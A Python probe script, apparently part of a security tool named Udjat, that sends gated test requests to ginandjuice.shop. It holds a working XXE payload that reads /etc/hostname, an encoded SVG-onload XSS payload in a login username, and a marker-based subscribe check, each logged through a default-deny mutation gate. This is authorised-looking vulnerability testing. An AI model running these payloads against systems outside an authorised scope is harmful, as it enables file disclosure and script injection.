"""Round-10 mutation checks, one request each, behind the in-tool gate.

Every request here is a state-changing POST on a live target, so each one goes
through ``app.mutation`` first: the gate prints the method, endpoint, reason and
body size, and appends the decision to ``data/mutations.jsonl``.  The default
policy refuses; this script is meant to be run with

    UDJAT_MUTATION_POLICY=allow UDJAT_MUTATION_SCOPE=ginandjuice.shop \
    UDJAT_MUTATION_LOG=labs/real-world/mutations-round10.jsonl \
    python labs/real-world/probe_mutations_round10.py --which xxe

Nothing is retried.  A request that comes back inconclusive stays inconclusive
and is reported as such.
"""

from __future__ import annotations

import argparse
import json
import sys
import urllib.error
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from app import mutation  # noqa: E402

UA = "Udjat/1.0 (authorized read-only+confirmed verifier)"


def send(method: str, url: str, body: bytes, headers: dict[str, str],
         reason: str) -> tuple[int | None, dict[str, str], str]:
    if not mutation.permit(method, url, body, reason):
        raise SystemExit("refused by the mutation gate; nothing was sent")
    req = urllib.request.Request(url, data=body, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=25) as resp:
            raw = resp.read(4000).decode("utf-8", "replace")
            return resp.status, {k.lower(): v for k, v in resp.headers.items()}, raw
    except urllib.error.HTTPError as exc:
        raw = exc.read(4000).decode("utf-8", "replace")
        return exc.code, {k.lower(): v for k, v in (exc.headers or {}).items()}, raw


XXE_BODY = b"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [<!ENTITY udjat SYSTEM "file:///etc/hostname">]>
<stockCheck><productId>1</productId><storeId>&udjat;</storeId></stockCheck>
"""


def xxe() -> int:
    url = "https://ginandjuice.shop/catalog/product/stock"
    status, _headers, body = send(
        "POST", url, XXE_BODY,
        {"Content-Type": "application/xml", "User-Agent": UA},
        "XXE: read /etc/hostname through a DOCTYPE entity (no out-of-band)",
    )
    print(f"status={status} len={len(body)}")
    print("body:", body[:600].replace("\n", " "))
    return 0


def _session_opener():
    import http.cookiejar

    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(jar)), jar


def _csrf_token(opener) -> str:
    """Read the single-use token the subscribe form ships with (read-only).

    The token is bound to the session cookie, so the GET and the POST have to
    share one cookie jar; a token fetched without it answers "Invalid CSRF"."""
    import re

    req = urllib.request.Request("https://ginandjuice.shop/blog",
                                 headers={"User-Agent": UA})
    with opener.open(req, timeout=25) as resp:
        html = resp.read(200_000).decode("utf-8", "replace")
    match = re.search(r"name=['\"]csrf['\"]\s+value=['\"]([^'\"]+)", html)
    return match.group(1) if match else ""


def subscribe() -> int:
    url = "https://ginandjuice.shop/catalog/subscribe"
    marker = "udjatxssr10"
    opener, _jar = _session_opener()
    token = _csrf_token(opener)
    print("csrf token obtained:", bool(token))
    payload = {"email": f"{marker}@example.invalid"}
    if token:
        payload["csrf"] = token
    body = json.dumps(payload).encode()
    if not mutation.permit(
            "POST", url, body,
            "Subscribe XSS: one subscription with a reserved .invalid address, "
            "canary in the local part"):
        raise SystemExit("refused by the mutation gate; nothing was sent")
    req = urllib.request.Request(
        url, data=body, method="POST",
        headers={"Content-Type": "application/json", "User-Agent": UA})
    try:
        with opener.open(req, timeout=25) as resp:
            status = resp.status
            response = resp.read(4000).decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        status = exc.code
        response = exc.read(4000).decode("utf-8", "replace")
    print(f"status={status} len={len(response)}")
    print("reflected:", marker in response)
    print("body:", response[:600].replace("\n", " "))
    return 0


def login() -> int:
    import re

    url = "https://ginandjuice.shop/login"
    marker = "udjatloginr10"
    opener, _jar = _session_opener()
    with opener.open(urllib.request.Request(url, headers={"User-Agent": UA}),
                     timeout=25) as resp:
        page = resp.read(200_000).decode("utf-8", "replace")
    match = re.search(r"name=['\"]csrf['\"]\s+value=['\"]([^'\"]+)", page)
    token = match.group(1) if match else ""
    print("csrf token obtained:", bool(token))
    form = (f"username={marker}%3Csvg%2Fonload%3Dalert(1)%3E"
            + (f"&csrf={token}" if token else "")
            + "&password=not-a-real-password").encode()
    if not mutation.permit(
            "POST", url, form,
            "Login XSS: one failed login with a marker in the username field"):
        raise SystemExit("refused by the mutation gate; nothing was sent")
    req = urllib.request.Request(
        url, data=form, method="POST",
        headers={"Content-Type": "application/x-www-form-urlencoded",
                 "User-Agent": UA})
    try:
        with opener.open(req, timeout=25) as resp:
            status = resp.status
            body = resp.read(4000).decode("utf-8", "replace")
            location = resp.headers.get("Location", "")
    except urllib.error.HTTPError as exc:
        status = exc.code
        body = exc.read(4000).decode("utf-8", "replace")
        location = (exc.headers or {}).get("Location", "")
    print(f"status={status} location={location!r} len={len(body)}")
    print("marker in body:", marker in body)
    print("body:", body[:600].replace("\n", " "))
    return 0


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--which", choices=["xxe", "subscribe", "login"], required=True)
    args = ap.parse_args()
    return {"xxe": xxe, "subscribe": subscribe, "login": login}[args.which]()


if __name__ == "__main__":
    raise SystemExit(main())
